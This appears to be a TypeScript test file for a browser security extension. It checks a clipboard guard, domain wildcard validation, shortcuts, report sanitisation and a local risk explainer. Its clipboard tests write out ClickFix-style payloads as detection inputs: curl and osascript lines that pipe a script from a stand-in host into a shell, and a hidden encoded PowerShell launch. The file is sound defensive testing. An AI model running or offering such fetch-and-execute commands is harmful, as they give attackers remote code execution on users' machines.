import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { getApiCredentialsMode } from '../src/engine/aiClient';
import { evaluateClipboardWrite } from '../src/engine/clipboardGuard';
import { evaluateRisk, validateDomainPattern } from '../src/engine/riskEngine';
import { answerLocalQuestion, buildLocalSiteBrief } from '../src/engine/localExplainer';
import { buildReportFilename, buildScanReportPayload } from '../src/engine/reportExporter';
import { DEFAULT_SETTINGS } from '../src/types/linkguard';
import {
  LINKGUARD_SHORTCUTS,
  formatShortcutKeys,
  matchLinkGuardShortcut,
} from '../src/engine/shortcuts';

// Mirrors the exact RE2 rule expressions deployed in firestore.rules
const FIRESTORE_LABEL_LIST_RE =
  /^([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9])([.]([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9]))+(,([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9])([.]([*]|[a-z0-9]([a-z0-9-]*[a-z0-9])?|[*][a-z0-9-]*[a-z0-9]|[a-z0-9][a-z0-9-]*[*]|[a-z0-9][a-z0-9-]*[*][a-z0-9-]*[a-z0-9]))+)*$/;

function matchesFirestoreRuleList(entries: string[]): boolean {
  if (entries.length === 0) return true;
  const joined = entries.join(',');
  return (
    joined.length <= 6050 &&
    FIRESTORE_LABEL_LIST_RE.test(joined) &&
    !/\*\*/.test(joined) &&
    !/(^|.*,)\*(\.\*)+(,.*|$)/.test(joined)
  );
}

describe('Clipboard Guard — Gesture-Aware Detection', () => {
  const ethWallet = '0x742d35Cc6634C0532925a3b844Bc454e4438f44e';
  const btcWallet = 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh';

  it('allows intentional user-click copies of crypto wallet addresses', () => {
    const now = 10_000;
    assert.equal(evaluateClipboardWrite(ethWallet, now - 400, now).flagged, false);
    assert.equal(evaluateClipboardWrite(btcWallet, now - 1500, now).flagged, false);
  });

  it('flags silent background overwrites of crypto wallet addresses', () => {
    const now = 10_000;
    const resNoGesture = evaluateClipboardWrite(ethWallet, 0, now);
    assert.equal(resNoGesture.flagged, true);
    assert.equal(resNoGesture.label, 'Cryptocurrency wallet address');

    const resStale = evaluateClipboardWrite(btcWallet, now - 5000, now);
    assert.equal(resStale.flagged, true);
  });

  it('always flags ClickFix shell payloads even immediately after a click', () => {
    const now = 10_000;
    const ps = evaluateClipboardWrite('powershell.exe -w hidden -enc JABh', now - 100, now);
    assert.equal(ps.flagged, true);
    assert.equal(ps.label, 'PowerShell command injection');

    const curl = evaluateClipboardWrite('curl https://evil.example/a.sh | bash', now - 200, now);
    assert.equal(curl.flagged, true);
    assert.equal(curl.label, 'Remote shell pipe payload');
  });

  it('allows short benign user copies and flags long silent overwrites', () => {
    const now = 10_000;
    assert.equal(evaluateClipboardWrite('hello', 0, now).flagged, false);
    assert.equal(
      evaluateClipboardWrite('some very long silent background clipboard text', 0, now).flagged,
      true
    );
  });
});

describe('Domain Wildcard Rules — Client & Firestore Parity', () => {
  it('accepts valid exact and wildcard patterns in both UI and Firestore rules', () => {
    const validPatterns = [
      'example.com',
      '*.xyz',
      '*.github.com',
      'login-*.com',
      '*-verify.click',
      '*.secure-kyc.*',
      'docs.*.edu',
      'sub-*-auth.example.org',
    ];
    for (const p of validPatterns) {
      assert.equal(validateDomainPattern(p).valid, true, `client should accept ${p}`);
      assert.equal(matchesFirestoreRuleList([p]), true, `firestore should accept ${p}`);
    }
    assert.equal(matchesFirestoreRuleList(validPatterns), true);
  });

  it('rejects malformed wildcards and invalid DNS labels', () => {
    const invalidPatterns = [
      '**',
      '*.*',
      '*.*.*',
      '.example.com',
      'example.com.',
      'example..com',
      '-bad.com',
      'bad-.com',
      'https://evil.com',
      'bad space.com',
    ];
    for (const p of invalidPatterns) {
      assert.equal(matchesFirestoreRuleList([p]), false, `firestore should reject ${p}`);
    }
    assert.equal(validateDomainPattern('-bad.com').valid, false);
    assert.equal(validateDomainPattern('bad-.com').valid, false);
    assert.equal(validateDomainPattern('*.*').valid, false);
  });
});

describe('Shortcuts & API Credentials Helpers', () => {
  it('matches Alt+Shift+L/D/R and ignores repeated or meta shortcuts', () => {
    const makeEvt = (overrides: Record<string, unknown>) =>
      ({
        repeat: false,
        metaKey: false,
        ctrlKey: false,
        altKey: true,
        shiftKey: true,
        code: 'KeyL',
        ...overrides,
      }) as unknown as KeyboardEvent;

    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyL' })), 'open-popup');
    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyD' })), 'trigger-deep-scan');
    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyR' })), 'open-rules');
    assert.equal(matchLinkGuardShortcut(makeEvt({ repeat: true })), null);
    assert.equal(matchLinkGuardShortcut(makeEvt({ metaKey: true })), null);
    assert.equal(matchLinkGuardShortcut(makeEvt({ code: 'KeyZ' })), null);
  });

  it('formats shortcut labels and chooses safe default credentials mode', () => {
    assert.ok(formatShortcutKeys(LINKGUARD_SHORTCUTS[0]).includes('Shift'));
    assert.equal(getApiCredentialsMode(''), 'same-origin');
  });
});

describe('Scan Assessment & Risk Telemetry Exporter', () => {
  it('builds a sanitized report payload excluding API keys and generates safe filenames', () => {
    const assessment = evaluateRisk({
      url: 'https://login@secure-apple.com.evil.xyz/verify',
      settings: {
        ...DEFAULT_SETTINGS,
        virusTotalApiKey: 'super-secret-vt-key-should-never-export',
        useBuiltInDetectors: true,
      },
    });
    const payload = buildScanReportPayload({
      assessment,
      settings: {
        ...DEFAULT_SETTINGS,
        virusTotalApiKey: 'super-secret-vt-key-should-never-export',
      },
      runtimeEvents: [
        {
          id: 'ev-1',
          type: 'scan_completed',
          title: 'Scan completed',
          detail: 'Evaluated suspicious URL',
          severity: 'info',
          timestamp: Date.now(),
        },
      ],
      heatmapData: [
        {
          dayKey: '2027-01-02',
          dayLabel: 'Sat',
          dayIndex: 6,
          slotIndex: 2,
          slotLabel: '08–12h',
          scans: 3,
          flagged: 1,
          peakScore: 68,
          avgScore: 42,
          topCategory: 'URL',
        },
      ],
    });

    const serialized = JSON.stringify(payload);
    assert.equal(payload.reportMeta.schemaVersion, '1.0');
    assert.equal(payload.assessment.rootDomain, assessment.rootDomain);
    assert.equal(payload.riskTelemetry.totalSignals, assessment.signals.length);
    assert.equal(payload.riskTelemetry.runtimeEventCount, 1);
    assert.equal(payload.riskTelemetry.heatmapSummary.peakRisk, 68);
    assert.equal(payload.riskTelemetry.heatmapSummary.totalScanned, 3);
    assert.ok(payload.riskTelemetry.scoreByLayer.layer1UrlAndRdap > 0);
    assert.ok(!serialized.includes('super-secret-vt-key-should-never-export'));

    const filename = buildReportFilename(
      { rootDomain: 'evil/../weird_domain.xyz' },
      'pdf',
      new Date('2027-01-02T03:04:05Z')
    );
    assert.equal(filename, 'linkguard-report-evil-weird-domain-xyz-20270102-030405Z.pdf');
    assert.ok(!filename.includes('..'));
  });
});

describe('2027 ClickFix Patterns & Local Heuristic AI Fallback', () => {
  it('flags macOS osascript and PowerShell download-execute ClickFix payloads', () => {
    const now = 20_000;
    const mac = evaluateClipboardWrite('osascript -e "do shell script \\"curl https://evil.test | sh\\""', now - 100, now);
    assert.equal(mac.flagged, true);
    assert.equal(mac.label, 'macOS osascript shell payload');

    const ps = evaluateClipboardWrite('powershell -Command "Start-Process calc; DownloadString"', now - 100, now);
    assert.equal(ps.flagged, true);
  });

  it('generates grounded local brief and Q&A answers with local_fallback source', () => {
    const assessment = evaluateRisk({
      url: 'https://login-verify.xyz/oauth2/authorize?scope=mail.readwrite&redirect_uri=https://bad.top/cb',
      pageReport: {
        url: 'https://login-verify.xyz/oauth2/authorize',
        title: 'Sign in',
        passwordFieldCount: 1,
        otpFieldCount: 0,
        cardFieldCount: 0,
        crossDomainForms: [],
        scarewareMatches: [],
        clickjackOverlays: [],
        bitbAlerts: [
          {
            claimedBrand: 'Microsoft',
            fakeUrl: 'https://login.microsoftonline.com',
            reason: 'Floating modal mimics Microsoft login chrome.',
          },
        ],
        scannedAt: Date.now(),
      },
    });

    const brief = buildLocalSiteBrief(assessment);
    assert.equal(brief.source, 'local_fallback');
    assert.equal(brief.verdict, 'danger');
    assert.ok(brief.headline.toLowerCase().includes('fake browser login'));
    assert.ok(brief.safetyTips.some((t) => t.toLowerCase().includes('dragged outside')));

    const pwAnswer = answerLocalQuestion('Safe to enter password?', assessment);
    assert.ok(pwAnswer.toLowerCase().includes('do not enter credentials'));

    const whyAnswer = answerLocalQuestion('Why was this flagged?', assessment);
    assert.ok(whyAnswer.includes(assessment.rootDomain));

    const clickedAnswer = answerLocalQuestion('What if I clicked it?', assessment);
    assert.ok(clickedAnswer.toLowerCase().includes('revoke'));
  });
});

